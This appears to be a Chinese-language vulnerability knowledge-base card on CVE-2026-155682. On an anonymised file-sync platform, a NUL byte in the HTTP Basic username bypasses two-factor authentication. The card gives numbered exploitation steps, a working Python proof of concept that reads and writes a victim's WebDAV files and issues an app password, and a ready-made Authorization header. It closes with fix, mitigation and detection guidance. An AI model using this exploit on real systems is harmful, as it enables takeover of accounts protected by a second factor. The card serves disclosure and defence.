---
id: web-generic-auth-nul-byte-login-name-2fa-policy-credential-mismatch
title: 登录名 NUL 字节绕过 2FA（CVE-2026-155682）：策略路径按原样 admin+NUL 查库 0 行判未启用 2FA，凭据路径 str_replace 去 NUL 后以 admin 验密码
type: scenario
domain: web
path: web/generic/auth
technique: nul-byte-login-name-policy-credential-normalization-2fa-bypass
tags:
- web
- auth
- 2fa-bypass
- nul-byte
- php
- normalization
- basic-auth
- webdav
- cve-2026-155682
- session
cve:
- CVE-2026-155682
severity: high
confidence: high
status: verified
created: '2026-12-25'
updated: '2026-12-25'
affected_versions: 某自托管文件同步协作平台 Server：< 33.0.11 / < 34.0.6 / < 35.0.3（33.0.11、34.0.6、35.0.3 起修复）
verification:
  verified_by: verifier-V1549
  verified_at: '2026-12-25T19:20:22+08:00'
  notes: 已对照原文核对：CVE 号、版本区间（< 33.0.11 / < 34.0.6 / < 35.0.3）、机制、步骤与实测输出（含 303/200/303、72 字符应用密码与页面字节数）与原文一致；产品名已匿名化。
url: /docs/web/generic/auth/web-generic-auth-nul-byte-login-name-2fa-policy-credential-mismatch/
draft: false
kb_aliases:
- 登录名 NUL 字节 2FA 绕过
- trailing NUL username 2FA bypass
- NUL 字节登录名
- 2FA 策略查空用户
- admin\0 2FA bypass
- str_replace 去 NUL
- 用户名规范化不一致 2FA
- HTTP Basic NUL 字节
- CVE-2026-155682
---

## 一句话结论

某自托管文件同步与协作平台的密码登录汇合到 `Session::logClientIn($user, $password, $request, $throttler)`：2FA 策略检查 `isTwoFactorEnforced($username)` 拿未清洗的原样用户名去查用户，而真正校验密码的 `Manager::checkPasswordNoLogging()` 先 `str_replace("\0", '', $loginName)` 剥掉 NUL。攻击者已知目标用户密码时，在 HTTP Basic 用户名任意位置塞一个 NUL（如 `admin\0`）：策略路径在 SQLite/MariaDB 上查 `admin\0` 为 0 行 → 判定“无此用户/未启用 2FA”→ 放行；凭据路径剥成 `admin` → 密码校验通过 → 会话落在真实 `admin` 上，绕过 2FA；WebDAV 直接可读写删该用户文件，OCS/页面再带 `Cookie: cookie_test=1` 可签发 72 字符应用密码（CVE-2026-155682）。

## 原理

- **两条路径看到的登录名不同**：`logClientIn()` 的 2FA 闸门是 `if (!$isTokenPassword && ($this->isTokenAuthEnforced() || $this->isTwoFactorEnforced($user))) { $this->handleLoginFailed(...); throw new PasswordLoginForbiddenException(); }`，`$user` 是 Basic 头解出来的原始登录名。`isTwoFactorEnforced($username)`（`Session.php:495`）里 `$user = $this->manager->get($username); if (is_null($user)) { $users = $this->manager->getByEmail($username); if (empty($users)) return false; ... }`——`admin\0` 查 `oc_users.uid` 取不到行、按邮箱也取不到，于是提前 `return false`。
- **凭据路径会把 NUL 删掉**：`loginWithPassword()` → `Manager::checkPasswordNoLogging($loginName, $password)`（`Manager.php:248`）最开头 `$loginName = str_replace("\0", '', $loginName); $password = str_replace("\0", '', $password);`，`admin\0` 变成 `admin`，随后 `$backend->checkPassword('admin', $password)` 命中并返回 `$uid='admin'`，`getUserObject('admin', $backend)` 拿到真实用户对象，`completeLogin()` 把会话挂到 `admin` 名下。
- **NUL 为什么能带进 PHP 字符串**：HTTP Basic 头 base64 解码后是字节串 `admin\0:password`（例 `YWRtaW4AOkFkbWluUGFzczEyMyE=`，用户名字节 `61 64 6d 69 6e 00`）。PHP 字符串带长度前缀，NUL 不会被截断；`tryBasicAuthLogin()` 直接取 `$request->server['PHP_AUTH_USER']`，没有 trim、没有字符集校验、没有 NUL 过滤；`"admin\0"` 与数据库里的 `admin` 不是同一个字符串。
- **数据库后端决定策略路径查不查得到**：SQLite 3.45.3 与 MariaDB 11 对参数按字节比较，`WHERE uid = 'admin\0'` 返回 0 行 → `isTwoFactorEnforced()` 返回 false → 2FA 不拦，进入凭据路径命中。PostgreSQL 16 的服务端文本协议在 NUL 处截断，`WHERE uid = 'admin\0'` 反而匹配到 `admin` → 策略路径找到用户 → 2FA 照常生效 → 401 `PasswordLoginForbidden`。所以“SQLite 等按字面比较 NUL 的库”是前提；实测 MariaDB 11 也命中，PostgreSQL 16 不命中。
- **为什么这是双名分裂**：`isTwoFactorEnforced()` 把“查不到用户”直接当“该登录名无需 2FA”，没有区分“本来没有这个用户名”和“这是同一用户的另一种写法”；同一请求里策略检查和凭据检查用了不同的字符串规范化（原样 vs 去 NUL），导致一个查空、一个命中。
- **WebDAV 与 OCS/页面两条出口**：`/remote.php/dav/` 是 SabreDAV 栈，没有 AppFramework 的 `TwoFactorMiddleware`；`logClientIn()` 返回 true 后直接按已登录用户处理：`PROPFIND` 207、`PUT` 201、`GET` 200，可读/写/删 `admin` 的 DAV 目录。`/ocs/v2.php/*` 与 `/index.php/*` 要过 `TwoFactorMiddleware::beforeController()` → `needsSecondFactor($user)`；NUL 登录建立的会话没有 2FA 完成标记，默认 303 到 `/login/selectchallenge`，需要再带 `Cookie: cookie_test=1` 才放行（`supportsCookies()` 只认该 cookie，触发 `createSessionToken()`，session token 不在 `login_token_2fa` 名单 → `needsSecondFactor()` 返回 false；完整链见关联卡）。
- **应用密码与持久访问**：`getAppPassword()` 从 `credentialStore->getLoginCredentials()->getLoginName()` 取到登录时原名 `admin\0`，签发的 token `login_name` 写成 `admin\0`；之后用该 72 字符应用密码做 Basic 密码时，用户名仍须写 `admin\0` 才匹配（写 `admin` 返回 401）。
- **负向对照**：`admin\0x` 去 NUL 后是 `adminx` 查不到 → 401；尾随空格 `admin ` 不剥、查不到 → 401；`Admin`（大小写变体）被大小写不敏感查询解析到 `admin`、2FA 照常生效（返回 `PasswordLoginForbidden`）→ 401；`\0` 单独 401；错误密码 + `admin\0` 401；无 Authorization 401。NUL 变体实测：尾 `admin\0`、前导 `\0admin`、中间 `ad\0min`、双 NUL `admin\0\0` 全部 207。

## 触发条件

- 目标平台版本在受影响区间（< 33.0.11 / < 34.0.6 / < 35.0.3）且目标用户启用了 2FA，或实例用 `twofactor_enforced` / `twofactor_enforced_groups` 强制 2FA。
- 攻击者已知目标用户密码（本漏洞是 2FA 绕过，不是密码绕过）。
- 数据库后端对 NUL 按字面比较（SQLite、MariaDB 实测命中）；PostgreSQL 16 在 NUL 处截断参数，不成立。
- 能访问平台的 HTTP 端口与 WebDAV（`/remote.php/dav/`）或 OCS/页面端点；OCS/页面/应用密码路径另需 `Cookie: cookie_test=1`。
- 登录名中可注入 NUL 字节（原文用 HTTP Basic 头 base64 的原始字节验证；其他登录入口原文未测）。

## 利用步骤

1. 确认目标为受影响版本且目标用户/实例开启 2FA；准备已知的该用户密码。
2. 构造 Basic 头：`base64(b"admin\x00:" + password)`，示例 `YWRtaW4AOkFkbWluUGFzczEyMyE=`；用户名字节为 `61 64 6d 69 6e 00`。
3. 直接打 WebDAV：`PROPFIND /remote.php/dav/`（`Depth: 0`）带该 Authorization，命中返回 207；随后 `PUT /remote.php/dav/files/admin/proof.txt` 返回 201、`GET` 200，操作落在 `admin` 目录。
4. 打 OCS/页面：加 `OCS-APIRequest: true` 与 `Cookie: cookie_test=1`；`GET /ocs/v2.php/cloud/user?format=json` 200 `ocs:ok id=admin`；`GET /index.php/apps/files/` 200。不带 `cookie_test` 或换成 `foo=bar` 均 303 到 `/login/selectchallenge`。
5. 签发应用密码：`GET /ocs/v2.php/core/getapppassword`（带 `cookie_test`）200，返回 72 字符应用密码；之后 Basic 用该密码作密码、用户名仍写 `admin\0` 可继续访问（用户名写 `admin` 为 401）。
6. 对照验证：普通 `admin:password` 在 2FA 开启时应 401 `PasswordLoginForbidden`；错误密码、`admin\0x`、尾随空格、`Admin` 等变体均应 401。

## PoC

```python
import base64, http.client

HOST, PORT = "127.0.0.1", 18180
PW = b"AdminPass123!"     # 需要已知的受害者密码
USER = b"admin\x00"       # 登录名任意位置带 NUL

def req(method, path, headers=None, body=None, user=USER, pw=PW):
    h = {"Authorization": "Basic " + base64.b64encode(user + b":" + pw).decode()}
    h.update(headers or {})
    c = http.client.HTTPConnection(HOST, PORT, timeout=10)
    c.request(method, path, body=body, headers=h)
    r = c.getresponse(); data = r.read(); c.close()
    return r.status, dict(r.getheaders()), data

# 1) WebDAV 不需要 cookie_test：2FA 被跳过，207 拿到 admin 的 DAV 目录
print(req("PROPFIND", "/remote.php/dav/", {"Depth": "0"})[0])             # 207
print(req("PUT", "/remote.php/dav/files/admin/proof.txt", body=b"x")[0])  # 201
print(req("GET", "/remote.php/dav/files/admin/proof.txt")[2])             # b'x'

# 2) OCS/页面需 Cookie: cookie_test=1（中间件放行链见关联卡）
H = {"OCS-APIRequest": "true", "Accept": "application/json", "Cookie": "cookie_test=1"}
print(req("GET", "/ocs/v2.php/cloud/user?format=json", H)[0])             # 200
st, _, b = req("GET", "/ocs/v2.php/core/getapppassword", H)              # 200，72 字符应用密码
print(st, len(b))
```

原始请求头（base64 解码后为 `admin\0:AdminPass123!`）：

```
Authorization: Basic YWRtaW4AOkFkbWluUGFzczEyMyE=
Cookie: cookie_test=1        # 仅 OCS/页面/签发应用密码路径需要
OCS-APIRequest: true
```

## 变体与关联

- NUL 位置任意：尾/前导/中间/双 NUL 均命中（`str_replace` 删除全部 NUL）；`admin\0x` 去 NUL 后变 `adminx` 失效；大小写变体 `Admin` 被解析到 `admin` 后 2FA 照常生效。
- 变体：若登录支持邮箱（`getByEmail($username)` 在同一策略路径），理论上可对邮箱登录名做同类 NUL 变体；原文只测了 admin 用户名。
- 关联：[[web-generic-auth-2fa-middleware-session-token-not-in-2fa-list-cookie-test]]（OCS/页面/`getapppassword` 所需的 `cookie_test` 中间件放行链）、[[web-generic-auth-2fa-first-factor-direct-dashboard-bypass]]、[[web-generic-auth-2fa-answer-count-key-presence-bypass]]、[[web-generic-auth-2fa-user-parameter-tampering-code-bruteforce]]、[[web-generic-auth-php-trim-comparison-null-byte-bypass]]（另一类 PHP NUL/trim 认证绕过）、[[web-generic-auth-unicode-casefold-login-upper-lower-conflict]]、[[web-generic-auth-exact-uppercase-blacklist-normalized-lookup-bypass]]（同属“不同路径规范化不一致”族）。
- 边界：PostgreSQL 16 上 NUL 在文本参数中被截断，策略路径也能查到 `admin`，2FA 生效（401）；平台未启用 2FA 时该手法无意义；密码错误则凭据路径失败；版本 ≥ 33.0.11 / 34.0.6 / 35.0.3 时 `checkPasswordNoLogging()` 直接拒绝含 NUL 的登录名，全部 401。

## 检测与防御

- **修复**：升级至 33.0.11 / 34.0.6 / 35.0.3 或更高。上游修复把 `checkPasswordNoLogging()` 开头的 `str_replace("\0", '', $loginName)` 改为 `if (str_contains($loginName, "\0")) return false;`（密码仍可剥 NUL），并新增测试断言含 NUL 的登录名返回 false 且不调用后端 `checkPassword`。
- **临时缓解**：设置 `token_auth_enforced=true`（对非 token 密码全部抛 `PasswordLoginForbiddenException`，强制用应用密码/token）；前置反向代理在 base64 解码后检查 `Authorization: Basic` 的用户名段是否含 `0x00` 并拒绝；保持 `twofactor_enforced` 开启。
- **代码审计**：找“策略检查按原样字符串查用户、凭据检查再规范化/替换字符”的双路径；`checkPasswordNoLogging()` 开头仍为 `str_replace("\0", '', $loginName)` 且版本在修复前即高风险；核对 Basic、表单、token 等登录入口是否用同一规范化函数。
- **检测/排查**：查 `oc_authtoken.login_name` 是否含 NUL：`SELECT id, uid, hex(login_name), type FROM oc_authtoken WHERE instr(login_name, char(0)) > 0;`；抓包解码 `Authorization: Basic` 看用户名字节是否含 `00`；OCS/页面访问是否带 `cookie_test`；登录日志中 NUL 不可见，需用 `xxd`/`hex()` 查看。
- **测试方法**：对 Basic 认证端点跑身份串变异矩阵（exact、尾/前导/中间/双 NUL、NUL 后缀、空格前后、大小写、empty），比较状态码；若 exact 被拒而变体成功即判定规范化绕过（`CANON-BYPASS`）。
